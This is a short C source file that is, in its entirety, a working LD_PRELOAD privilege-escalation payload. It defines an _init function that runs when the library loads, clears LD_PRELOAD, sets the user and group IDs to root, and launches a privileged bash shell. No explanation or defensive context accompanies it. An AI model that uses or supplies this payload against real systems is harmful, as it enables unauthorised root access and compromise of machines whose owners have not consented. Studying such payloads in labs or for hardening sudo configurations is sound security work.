#include <stdio.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD"); // prevents recursion in child shells
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
